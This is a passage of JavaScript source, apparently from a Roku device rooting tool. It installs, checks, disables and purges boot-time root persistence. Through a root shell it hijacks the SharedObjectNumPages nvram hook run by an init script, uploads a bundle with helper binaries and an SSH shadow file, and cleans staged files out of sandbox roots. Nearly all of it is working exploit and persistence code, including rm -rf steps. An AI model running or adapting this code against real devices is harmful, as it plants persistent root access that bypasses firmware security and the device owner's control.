        ? `if [ -f ${PERSIST_HOOK} ]; then cur=$(cat ${PERSIST_HOOK} | tr -d '\\r\\n'); if [ "$cur" = '${PERSIST_CONTENT}' ]; then rm -f ${PERSIST_HOOK}; else echo FOREIGN_HOOK >&2; exit 5; fi; fi; if [ -f ${PERSIST_BASE}/SharedObjectNumPages.pre ]; then mv -f ${PERSIST_BASE}/SharedObjectNumPages.pre ${PERSIST_HOOK}; fi; rm -f ${PERSIST_BASE}/ENABLED; printf '0\\n' > ${PERSIST_BASE}/attempts 2>/dev/null || true; chown app:app ${PERSIST_BASE}/attempts 2>/dev/null || true; sync; echo RP_DISABLED`
        : `if [ -f ${PERSIST_HOOK} ]; then cur=$(cat ${PERSIST_HOOK} | tr -d '\\r\\n'); [ "$cur" = '${PERSIST_CONTENT}' ] && rm -f ${PERSIST_HOOK} || { echo FOREIGN_HOOK >&2; exit 5; }; fi; rm -rf ${PERSIST_BASE}; sync; echo RP_PURGED`;
      const r = await rootShellExec(transport, host, cmd, { port: rootPort, timeoutMs: 15000 });
      result.output = (r.output || '').slice(0, 2000);
      if (!r.ok || !/RP_(DISABLED|PURGED)/.test(r.output)) throw new Error(t('r161ErrPersistAction', { out: result.output.slice(-160) || '?' }));
      result.ok = true; result.enabled = false;
      log(action === 'disable' ? t('r161LogPersistDisabled') : t('r161LogPersistPurged'), 'ok');
      return result;
    }
    if (action === 'status') {
      const cmd = `echo HOOK=$([ -f ${PERSIST_HOOK} ] && cat ${PERSIST_HOOK} | tr -d '\\r\\n' || echo disabled); echo ENABLED=$([ -f ${PERSIST_BASE}/ENABLED ] && echo 1 || echo 0); echo ATTEMPTS=$(cat ${PERSIST_BASE}/attempts 2>/dev/null || echo 0); echo MODE=$(cat ${PERSIST_BASE}/MODE 2>/dev/null || echo '?'); (cd ${PERSIST_BASE} 2>/dev/null && md5sum -c MANIFEST.md5 >/dev/null 2>&1 && echo MANIFEST=OK || echo MANIFEST=FAIL); echo DONE`;
      const r = await rootShellExec(transport, host, cmd, { port: rootPort, timeoutMs: 12000 });
      result.output = (r.output || '').slice(0, 2000);
      result.enabled = /HOOK=; \/bin\/sh \/nvram\/miragem\/rootpersist\/boot\.sh/.test(r.output) && /ENABLED=1/.test(r.output);
      result.ok = r.ok;
      result.hook = /HOOK=([^\n]*)/.exec(r.output)?.[1] || '';
      result.attempts = Number(/ATTEMPTS=(\d+)/.exec(r.output)?.[1] || 0);
      return result;
    }
    if (!target) throw new Error(t('r161ErrTargetInvalid', { reason: 'target' }));
    if (String(target.root_method || '') !== ROKU161_ROOT_METHOD) throw new Error(t('r161ErrPersistUnsupported'));
    if (!appZipBytes || !appZipBytes.length) throw new Error(t('r161ErrNoAppZip'));
    if (!helperBytes || !helperBytes.length) throw new Error(t('r161ErrHelperMissing'));
    if (target.root_chain?.helper_md5 && md5(helperBytes) !== String(target.root_chain.helper_md5).toLowerCase()) {
      throw new Error(t('r161ErrHelperMd5', { expected: target.root_chain.helper_md5, got: md5(helperBytes) }));
    }
    const files = unzipSync(asBytes(appZipBytes));
    const appx = {};
    const get = (name) => (files[name] ? normalizeBytes(files[name]) : null);
    for (const name of Object.keys(files).sort()) {
      if (!name.startsWith('bin/')) continue;
      const base = name.slice(4);
      if (!base || base.includes('/')) continue;
      if (base === 'ssh_shadow') { appx[base] = get(name); continue; }
      if (base === 'legacy_h536x') continue;
      appx[base] = get(name);
    }
    appx['target.env'] = utf8Encode(targetEnvFromTarget(target));
    appx['target.json'] = utf8Encode(JSON.stringify(target, null, 2) + '\n');
    appx['root_orch3'] = normalizeBytes(helperBytes);
    appx['root_orch3.args'] = utf8Encode(roku161RootArgs(target).join(' ') + '\n');
    const afterPortal = get('data/root_persist_after_portal.sh');
    if (!afterPortal) throw new Error(t('r161ErrPersistAsset', { file: 'data/root_persist_after_portal.sh' }));
    appx['rootpersist_after.sh'] = afterPortal;
    const bootSh = get('data/root_persist_boot.sh');
    const restoreHook = get('data/root_persist_restore_hook.sh');
    if (!bootSh || !restoreHook) throw new Error(t('r161ErrPersistAsset', { file: 'data/root_persist_boot.sh' }));
    appx['restore_hook.sh'] = restoreHook;
    if (!handoffScript) throw new Error(t('r161ErrPersistAsset', { file: 'handoff.sh' }));
    appx['handoff.sh'] = utf8Encode(String(handoffScript));
    appx['handoff.marker'] = utf8Encode('miragem-roku161-handoff\n');
    if (appx['after_root.sh'] && !appx['after_root_orig.sh']) appx['after_root_orig.sh'] = appx['after_root.sh'];
    if (!appx['miragemd'] || !appx['srpatch']) throw new Error(t('r161ErrPersistAsset', { file: 'bin/miragemd/srpatch' }));
    if (srpatchBytes && md5(appx['srpatch']) !== md5(srpatchBytes)) throw new Error(t('r161ErrPersistAsset', { file: 'srpatch md5' }));
    const manifestLines = [];
    for (const name of Object.keys(appx).sort()) manifestLines.push(`${md5(appx[name])}  appx/${name}`);
    const sourceTxt = [
      `created=${new Date().toISOString()}`,
      `target_id=${target.id}`,
      `mode=portal161`,
      `boot_script=root_persist_boot.sh`,
      `helper_md5=${md5(helperBytes)}`,
      `bundle_files=${Object.keys(appx).length}`,
      '',
    ].join('\n');
    const zipEntries = {
      'MODE': utf8Encode('portal161\n'),
      'MANIFEST.md5': utf8Encode(manifestLines.join('\n') + '\n'),
      'SOURCE.txt': utf8Encode(sourceTxt),
      'boot.sh': [bootSh, { mtime: FIXED_MTIME, attrs: (0o100000 | 0o755) << 16 }],
      'restore_hook.sh': [restoreHook, { mtime: FIXED_MTIME, attrs: (0o100000 | 0o755) << 16 }],
    };
    for (const name of Object.keys(appx).sort()) {
      const mode = (name === 'ssh_shadow') ? 0o600 : 0o755;
      zipEntries[`appx/${name}`] = [appx[name], { mtime: FIXED_MTIME, attrs: (0o100000 | mode) << 16 }];
    }
    const bundle = zipSync(zipEntries, { level: 6 });
    result.bundleMd5 = md5(bundle);
    result.files = Object.keys(appx).length;
    log(t('r161LogPersistBuild', { files: result.files, size: formatBytes(bundle.length), target: target.id }), 'info');
    await uploadBytesViaRootShell(transport, host, rootPort, '/tmp/rp-bundle.zip', bundle, log);
    const cleanupStage = `rm -rf /tmp/rp-stage /tmp/rp-bundle.zip; sync`;
    const check = await rootShellExec(transport, host,
      `[ -f /etc/init.d/S20nvram_sharedobject ] && grep -q SharedObjectNumPages /etc/init.d/S20nvram_sharedobject && grep -q shared_object_alloc /etc/init.d/S20nvram_sharedobject && echo HOOK_MECH_OK`,
      { port: rootPort, timeoutMs: 10000 });
    if (!check.ok || !/HOOK_MECH_OK/.test(check.output)) throw new Error(t('r161ErrPersistAction', { out: 'S20nvram_sharedobject/SharedObjectNumPages ausente' }));
    const prep = await rootShellExec(transport, host,
      `mkdir -p ${PERSIST_BASE}; had=0; if [ -f ${PERSIST_HOOK} ]; then cur=$(cat ${PERSIST_HOOK} | tr -d '\\r\\n'); if [ "$cur" != '${PERSIST_CONTENT}' ]; then if [ ! -f ${PERSIST_BASE}/SharedObjectNumPages.pre ]; then cp -a ${PERSIST_HOOK} ${PERSIST_BASE}/SharedObjectNumPages.pre; fi; fi; fi; [ -f ${PERSIST_BASE}/SharedObjectNumPages.pre ] && had=1; echo "RP_PREP had=$had"`,
      { port: rootPort, timeoutMs: 12000 });
    const had = /RP_PREP had=([01])/.exec(prep.output)?.[1] || '0';
    if (!prep.ok || !/RP_PREP/.test(prep.output)) throw new Error(t('r161ErrPersistAction', { out: (prep.output || '').slice(-160) || 'prep' }));
    const inst = await rootShellExec(transport, host,
      `rm -rf /tmp/rp-stage; mkdir -p /tmp/rp-stage; cd /tmp/rp-stage; busybox unzip -o /tmp/rp-bundle.zip >/dev/null; rm -rf ${PERSIST_BASE}/appx; cp -a appx ${PERSIST_BASE}/appx; cp -f boot.sh restore_hook.sh MANIFEST.md5 SOURCE.txt MODE ${PERSIST_BASE}/; chown -R 0:0 ${PERSIST_BASE}/appx ${PERSIST_BASE}/boot.sh ${PERSIST_BASE}/restore_hook.sh ${PERSIST_BASE}/MANIFEST.md5 ${PERSIST_BASE}/SOURCE.txt ${PERSIST_BASE}/MODE 2>/dev/null || true; chmod 755 ${PERSIST_BASE}/boot.sh ${PERSIST_BASE}/restore_hook.sh ${PERSIST_BASE}/appx; chmod 755 ${PERSIST_BASE}/appx/*; chmod 644 ${PERSIST_BASE}/MANIFEST.md5 ${PERSIST_BASE}/SOURCE.txt ${PERSIST_BASE}/MODE; chown app:app ${PERSIST_BASE} 2>/dev/null || chown 501:501 ${PERSIST_BASE} 2>/dev/null || true; chmod 755 ${PERSIST_BASE}; cd ${PERSIST_BASE}; md5sum -c MANIFEST.md5 >/dev/null || { echo MANIFEST_FAIL; exit 6; }; echo "HAD_PRE=${had}" > ${PERSIST_BASE}/ENABLED; echo 0 > ${PERSIST_BASE}/attempts; chown app:app ${PERSIST_BASE}/ENABLED ${PERSIST_BASE}/attempts 2>/dev/null || true; chmod 644 ${PERSIST_BASE}/ENABLED ${PERSIST_BASE}/attempts; echo '${PERSIST_CONTENT}' > ${PERSIST_HOOK}.new; chmod 644 ${PERSIST_HOOK}.new; mv -f ${PERSIST_HOOK}.new ${PERSIST_HOOK}; echo RP_INSTALLED`,
      { port: rootPort, timeoutMs: 30000 });
    if (!inst.ok || !/RP_INSTALLED/.test(inst.output)) throw new Error(t('r161ErrPersistAction', { out: (inst.output || '').slice(-200) || 'install' }));
    const fin = await rootShellExec(transport, host,
      `cd ${PERSIST_BASE} && md5sum -c MANIFEST.md5 >/dev/null && [ -f ${PERSIST_HOOK} ] && grep -q 'rootpersist/boot.sh' ${PERSIST_HOOK} && [ -f ${PERSIST_BASE}/ENABLED ] && ${cleanupStage} && echo RP_ENABLED`,
      { port: rootPort, timeoutMs: 15000 });
    result.output = (fin.output || '').slice(0, 4000);
    if (!fin.ok || !/RP_ENABLED/.test(fin.output)) throw new Error(t('r161ErrPersistAction', { out: result.output.slice(-200) || 'verify' }));
    result.ok = true; result.enabled = true; result.hook = PERSIST_CONTENT;
    log(t('r161LogPersistEnabled', { hook: PERSIST_HOOK, files: result.files, md5: result.bundleMd5.slice(0, 12) }), 'ok');
    log(t('r161LogPersistRebootHint'), 'warn');
    return result;
  } catch (e) {
    result.error = e.message || String(e);
    log(t('r161LogPersistFail', { err: result.error }), 'error');
    return result;
  }
}

/** Best-effort cleanup of files staged in the portal jail (requires root shell). */
export async function cleanupRoku161Temp(transport, host, { port = ROKU161_ROOT_PORT, tags = [] } = {}) {
  const safeTags = (tags || []).filter((x) => /^[a-z0-9]{2,12}$/i.test(String(x)));
  const pats = safeTags.map((x) => `"$r"/incoming/devlib_${x}.zip`).join(' ');
  const cmd = `for r in /proc/[0-9]*/root; do [ -d "$r/incoming" ] || continue; rm -rf "$r/incoming/w" "$r/incoming/m" "$r/cgi-bin/pkgs/p" "$r"/incoming/devlib_dcl_* ${pats}; done; echo CLEANED`;
  const res = await rootShellExec(transport, host, cmd, { port, timeoutMs: 8000 });
  return { ok: res.ok, output: res.output };
}
